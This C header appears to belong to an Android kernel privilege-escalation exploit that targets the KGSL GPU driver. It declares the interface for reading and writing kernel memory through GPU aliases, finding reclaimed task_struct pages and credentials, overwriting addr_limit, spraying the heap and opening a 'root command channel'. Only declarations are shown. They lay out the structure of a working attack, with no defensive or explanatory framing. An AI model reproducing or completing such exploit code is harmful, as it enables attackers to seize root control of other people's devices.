#ifndef ADDR_LIMIT_ROUTE_H
#define ADDR_LIMIT_ROUTE_H

#include <stddef.h>
#include <stdint.h>
#include <sys/types.h>

struct target_profile;

/* One reclaimed task_struct, addressed through its KGSL alias. */
struct addr_limit_task {
    uint64_t page;   /* KGSL alias of the reclaimed task page */
    uint64_t cred;   /* credential, kernel VA */
    pid_t pid;
    int idx;
};

/* Operations main.c lends to the route. */
struct addr_limit_host {
    const struct target_profile *profile;
    void *opaque;
    int (*gpu_read)(void *opaque, uint64_t src, uint32_t *out, int nwords);
    int (*gpu_write)(void *opaque, uint64_t dst, const uint32_t *values,
                     int nwords);
    int (*write_addr_limit)(void *opaque, uint64_t task_alias, uint64_t value);
    int (*perm_arm)(void *opaque, const struct addr_limit_task *task,
                    uint64_t task_kva, int trigger);
    int (*find_tasks)(void *opaque, struct addr_limit_task *out, size_t cap,
                      size_t *count);
    int (*task_is_root)(pid_t pid);
    int (*env_flag)(const char *name, int default_value);
    void (*release)(void *opaque, int idx);
};

/* Create the shared per-child state and the helper files before the spray. */
int addr_limit_prepare(const struct target_profile *profile, int children);

/* Child side, entered after the wake.  Never returns. */
void addr_limit_child(int idx);

/* Parent side.  Returns 0 once the root command channel is up. */
int addr_limit_run(struct addr_limit_host *host,
                   const struct addr_limit_task *candidates,
                   size_t candidate_count,
                   struct addr_limit_task *root_out);

#endif
